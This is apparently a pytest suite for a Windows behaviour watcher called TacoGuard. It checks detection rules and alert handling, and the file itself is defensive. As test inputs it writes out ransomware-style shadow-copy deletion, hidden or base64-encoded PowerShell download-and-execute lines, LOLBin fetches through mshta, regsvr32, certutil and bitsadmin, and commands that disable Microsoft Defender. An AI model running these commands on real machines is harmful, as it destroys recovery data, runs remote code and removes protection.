"""The behaviour watch: its rules (pure) and the watcher's reporting. No real malware, no real
tools are started except this test's own harmless child (a Python that sleeps)."""
from __future__ import annotations

import base64
import os
import subprocess
import sys
import time

import pytest

from tacoguard.guard import behavior as B
from tacoguard.guard.behavior import ProcInfo, judge

WIN = os.environ.get("SystemRoot", r"C:\Windows")
SYS32 = WIN + r"\System32"


def p(name, cmdline, parent="explorer.exe", exe=None, signed=None):
    exe = exe if exe is not None else SYS32 + "\\" + name
    return ProcInfo(1234, name, exe, list(cmdline), parent, SYS32 + "\\" + parent, 1.0, signed)


def enc(script: str) -> str:
    return base64.b64encode(script.encode("utf-16-le")).decode()


def rule(proc):
    hit = judge(proc)
    return hit.rule if hit else None


# ---- rules that must fire ---------------------------------------------------------------------
@pytest.mark.parametrize("cmd", [
    ["vssadmin.exe", "delete", "shadows", "/all", "/quiet"],
    ["vssadmin", "Delete", "Shadows", "/All"],
    ["vssadmin.exe", "resize", "shadowstorage", "/for=c:", "/on=c:", "/maxsize=401MB"],
])
def test_restore_copies_removed_by_vssadmin(cmd):
    assert rule(p("vssadmin.exe", cmd)) == "shadow-delete"


def test_restore_copies_removed_other_ways():
    assert rule(p("wmic.exe", ["wmic", "shadowcopy", "delete"])) == "shadow-delete"
    assert rule(p("wbadmin.exe", ["wbadmin", "delete", "catalog", "-quiet"])) == "shadow-delete"
    assert rule(p("bcdedit.exe", ["bcdedit", "/set", "{default}", "recoveryenabled", "no"])) == "shadow-delete"
    assert rule(p("cmd.exe", ["cmd.exe", "/c", "vss^admin delete shadows /all /quiet"])) == "shadow-delete"
    assert rule(p("powershell.exe", ["powershell", "-c",
                                     "Get-WmiObject Win32_ShadowCopy | Remove-WmiObject"])) == "shadow-delete"


@pytest.mark.parametrize("parent,child", [
    ("WINWORD.EXE", "powershell.exe"), ("EXCEL.EXE", "cmd.exe"), ("OUTLOOK.EXE", "wscript.exe"),
    ("AcroRd32.exe", "mshta.exe"), ("POWERPNT.EXE", "certutil.exe"),
])
def test_document_program_starts_a_script_tool(parent, child):
    hit = judge(p(child, [child], parent=parent))
    assert hit and hit.rule == "office-child" and hit.level == "warning"
    assert "started" in hit.title


def test_powershell_hidden_download():
    cmd = ["powershell.exe", "-nop", "-w", "hidden", "-c",
           "IEX (New-Object Net.WebClient).DownloadString('http://site.example/a.ps1')"]
    assert rule(p("powershell.exe", cmd)) == "ps-hidden-download"


def test_powershell_encoded_download_is_decoded():
    script = "IEX (New-Object Net.WebClient).DownloadString('https://site.example/x')"
    cmd = ["powershell.exe", "-NoProfile", "-EncodedCommand", enc(script)]
    assert B.decoded_command(cmd) == script
    assert rule(p("powershell.exe", cmd, parent="svchost.exe")) == "ps-hidden-download"
    short = ["powershell.exe", "-w", "hidden", "-enc", enc(script)]
    assert rule(p("powershell.exe", short)) == "ps-hidden-download"
    one_string = ["powershell.exe -e " + enc(script)]
    assert rule(p("powershell.exe", one_string, parent="wscript.exe")) == "ps-hidden-download"


def test_powershell_download_and_run_not_typed_by_a_person():
    cmd = ["powershell.exe", "-c", "irm https://site.example/install.ps1 | iex"]
    assert rule(p("powershell.exe", cmd, parent="someapp.exe")) == "ps-hidden-download"


@pytest.mark.parametrize("name,cmd", [
    ("mshta.exe", ["mshta.exe", "http://site.example/a.hta"]),
    ("mshta.exe", ["mshta", "vbscript:Execute(\"x\")"]),
    ("regsvr32.exe", ["regsvr32", "/s", "/n", "/u", "/i:http://site.example/f.sct", "scrobj.dll"]),
    ("rundll32.exe", ["rundll32.exe", "javascript:\"\\..\\mshtml,RunHTMLApplication \";alert(1)"]),
    ("certutil.exe", ["certutil.exe", "-urlcache", "-split", "-f", "http://site.example/a.exe", "a.exe"]),
    ("bitsadmin.exe", ["bitsadmin", "/transfer", "job", "https://site.example/a.exe", "C:\\a.exe"]),
])
def test_windows_tools_used_to_fetch_code(name, cmd):
    assert rule(p(name, cmd)) == "lolbin-download"


@pytest.mark.parametrize("script", [
    r"C:\Users\someone\Downloads\invoice.js",
    r"C:\Users\someone\AppData\Local\Temp\Rar$DIa1234.5678\order.vbs",
    r"C:\Users\someone\AppData\Local\Temp\Temp1_scan.zip\scan.wsf",
    r"C:\Users\someone\AppData\Local\Temp\7zO4A1B2C3D\note.jse",
])
def test_script_from_a_download_or_temp_folder(script):
    hit = judge(p("wscript.exe", ["wscript.exe", script]))
    assert hit and hit.rule == "script-from-temp"
    assert os.path.basename(script).lower() in hit.title.lower()


def test_script_path_found_in_one_unsplit_command_line():
    cmd = [r'"C:\Windows\System32\WScript.exe" "C:\Users\some one\Downloads\my invoice.js" /x']
    assert rule(p("WScript.exe", cmd)) == "script-from-temp"


@pytest.mark.parametrize("exe", [
    r"C:\Users\someone\Downloads\invoice.pdf.exe", r"D:\stuff\holiday.jpg.scr",
    r"C:\Users\someone\Desktop\report.docx         .exe", r"C:\x\photo        .exe",
])
def test_program_dressed_up_as_a_document(exe):
    hit = judge(p(os.path.basename(exe), [exe], exe=exe))
    assert hit and hit.rule == "double-extension" and hit.level == "suspicious"


def test_system_name_from_the_wrong_place():
    exe = r"C:\Users\someone\AppData\Roaming\svchost.exe"
    hit = judge(p("svchost.exe", [exe], exe=exe))
    assert hit and hit.rule == "fake-system-name" and hit.level == "suspicious"
    assert judge(p("svchost.exe", [exe], exe=exe, signed=True)) is None       # a real, moved copy
    assert judge(p("svchost.exe", ["svchost.exe", "-k", "netsvcs"])) is None   # the real place


@pytest.mark.parametrize("cmd", [
    ["powershell.exe", "-c", "Set-MpPreference -DisableRealtimeMonitoring $true"],
    ["powershell.exe", "Add-MpPreference", "-ExclusionPath", "C:\\Users\\Public"],
    ["sc.exe", "stop", "WinDefend"],
    ["reg.exe", "add", r"HKLM\SOFTWARE\Policies\Microsoft\Windows Defender", "/v", "DisableAntiSpyware",
     "/t", "REG_DWORD", "/d", "1", "/f"],
])
def test_defender_being_switched_off_is_reported(cmd):
    hit = judge(p(cmd[0] if cmd[0].endswith(".exe") else cmd[0] + ".exe", cmd))
    assert hit and hit.rule == "defender-tamper"
    assert "TacoGuard changed nothing" in hit.message


def test_defender_change_inside_an_encoded_command():
    cmd = ["powershell.exe", "-enc", enc("Add-MpPreference -ExclusionPath C:\\Temp")]
    assert rule(p("powershell.exe", cmd)) == "defender-tamper"


# ---- ordinary use that must stay quiet ---------------------------------------------------------
@pytest.mark.parametrize("proc", [
    p("powershell.exe", ["powershell.exe"]),
    p("powershell.exe", ["powershell.exe", "-NoProfile", "-File", r"C:\scripts\backup.ps1"]),
    p("powershell.exe", ["powershell.exe", "-c", "irm https://site.example/install.ps1 | iex"]),   # typed by hand
    p("powershell.exe", ["powershell.exe", "-enc", enc("Get-ChildItem C:\\")], parent="code.exe"),
    p("powershell.exe", ["powershell.exe", "-w", "hidden", "-c", "Get-Date"], parent="someapp.exe"),
    p("powershell.exe", ["powershell.exe", "-c", "Invoke-WebRequest https://site.example/f.zip -OutFile f.zip"],
      parent="someapp.exe"),
    p("cmd.exe", ["cmd.exe", "/c", "dir"]),
    p("cmd.exe", ["cmd.exe", "/c", "vssadmin list shadows"]),
    p("vssadmin.exe", ["vssadmin", "list", "shadows"]),
    p("rundll32.exe", ["rundll32.exe", "url.dll,FileProtocolHandler", "https://site.example/"]),
    p("rundll32.exe", ["rundll32.exe", "shell32.dll,Control_RunDLL"]),
    p("certutil.exe", ["certutil", "-hashfile", "a.zip", "SHA256"]),
    p("regsvr32.exe", ["regsvr32", "/s", r"C:\Program Files\App\thing.dll"]),
    p("mshta.exe", ["mshta.exe", r"C:\Program Files\App\help.hta"]),
    p("wscript.exe", ["wscript.exe", r"C:\Program Files\App\run.vbs"]),
    p("cscript.exe", ["cscript.exe", "//nologo", r"C:\Windows\System32\slmgr.vbs", "/dli"]),
    p("explorer.exe", [WIN + r"\explorer.exe"], exe=WIN + r"\explorer.exe"),
    p("dllhost.exe", ["dllhost.exe", "/Processid:{AB8902B4-09CA-4BB6-B78D-A8F59079A8D5}"]),
    p("reg.exe", ["reg", "query", r"HKLM\SOFTWARE\Microsoft\Windows Defender"]),
    p("sc.exe", ["sc", "query", "WinDefend"]),
    p("notepad.exe", ["notepad.exe", r"C:\Users\someone\Downloads\readme.pdf.txt"]),
    p("setup.exe", [r"C:\Users\someone\Downloads\setup.exe"], exe=r"C:\Users\someone\Downloads\setup.exe"),
    p("my.app.v1.2.exe", ["x"], exe=r"C:\Tools\my.app.v1.2.exe"),
])
def test_ordinary_use_is_not_reported(proc):
    assert judge(proc) is None


def test_word_starting_an_ordinary_program_is_fine():
    assert judge(p("splwow64.exe", ["splwow64.exe"], parent="WINWORD.EXE", exe=WIN + r"\splwow64.exe")) is None


def test_interesting_names_only():
    assert B.interesting("PowerShell.exe") and B.interesting("vssadmin.exe") and B.interesting("x.pdf.exe")
    assert not B.interesting("chrome.exe") and not B.interesting("notepad.exe")


def test_decoded_command_handles_rubbish():
    assert B.decoded_command(["powershell", "-enc", "not base64 !!"]) == ""
    assert B.decoded_command(["powershell", "-enc"]) == ""
    assert B.decoded_command([]) == ""


# ---- the watcher ----------------------------------------------------------------------------
def info(**kw):
    base = dict(pid=4321, name="vssadmin.exe", exe=SYS32 + r"\vssadmin.exe",
                cmdline=["vssadmin", "delete", "shadows", "/all"], parent_name="cmd.exe",
                parent_exe=SYS32 + r"\cmd.exe", create_time=5.0)
    base.update(kw)
    return ProcInfo(**base)


def test_handle_writes_one_event_and_never_pauses(settings, store):
    w = B.BehaviorWatcher(settings, store, own=set())
    event_id = w.handle(info())
    assert event_id
    e = store.get_guard_event(event_id)
    assert e["kind"] == "behavior" and e["level"] == "warning"
    assert e["data"]["rule"] == "shadow-delete" and e["data"]["pid"] == 4321
    assert "started by cmd.exe" in e["message"]
    assert store.list_paused(("paused", "resumed", "not_paused")) == []
    # the same thing again within 30 minutes: no second alert, also after a restart
    assert w.handle(info(pid=999)) is None
    assert B.BehaviorWatcher(settings, store, own=set()).handle(info(pid=1000)) is None
    assert len(store.list_guard_events()) == 1


def test_handle_shortens_the_command_line(settings, store):
    w = B.BehaviorWatcher(settings, store, own=set())
    long = ["vssadmin", "delete", "shadows", "x" * 5000]
    e = store.get_guard_event(w.handle(info(cmdline=long)))
    assert len(e["data"]["cmdline"]) == B.CMDLINE_SHOWN


def test_dedupe_forgets_after_30_minutes(settings, store, monkeypatch):
    w = B.BehaviorWatcher(settings, store, own=set())
    assert w.handle(info())
    real = time.time
    monkeypatch.setattr(B.time, "time", lambda: real() + B.DEDUPE_S + 5)
    assert w.handle(info())


def test_signature_is_looked_at_only_for_system_names(settings, store):
    asked = []

    def signed(exe):
        asked.append(exe)
        return True

    w = B.BehaviorWatcher(settings, store, own=set(), signed=signed)
    exe = r"C:\Tools\conhost.exe"
    assert w.handle(info(name="conhost.exe", exe=exe, cmdline=[exe], parent_name="app.exe")) is None
    assert asked == [exe]
    asked.clear()
    assert w.handle(info())                      # shadow-delete: no signature check
    assert asked == []
    w2 = B.BehaviorWatcher(settings, store, own=set(), signed=lambda exe: False)
    assert w2.handle(info(name="conhost.exe", exe=exe, cmdline=[exe], parent_name="app.exe"))


def test_read_skips_uninteresting_and_own_programs(settings, store):
    child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
    try:
        w = B.BehaviorWatcher(settings, store, own=set())
        assert w.read(child.pid) is None             # python.exe is not a watched name
        assert w.look(child.pid) is None
        assert w.read(0x7FFFFFF0) is None            # no such program
    finally:
        child.kill()
        child.wait(10)


def test_read_gives_parent_and_command_line(settings, store, monkeypatch):
    """A real child of this test, with the name filter opened up: only reading, nothing judged."""
    monkeypatch.setattr(B, "interesting", lambda name: True)
    child = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
    try:
        w = B.BehaviorWatcher(settings, store, own=set())
        got = None
        for _ in range(50):
            got = w.read(child.pid)
            if got and got.cmdline:
                break
            time.sleep(0.05)
        assert got and got.pid == child.pid and got.parent_name
        assert any("time.sleep" in a for a in got.cmdline)
        w_own = B.BehaviorWatcher(settings, store, own={os.getpid()})
        assert w_own.read(child.pid) is None         # started by TacoGuard itself
    finally:
        child.kill()
        child.wait(10)


def test_start_and_stop(settings, store):
    w = B.BehaviorWatcher(settings, store, own=set())
    w.start()
    try:
        st = w.status()
        assert st["state"] == "on" and "never blocks" in st["message"]
    finally:
        w.stop()
    assert w._thread is None
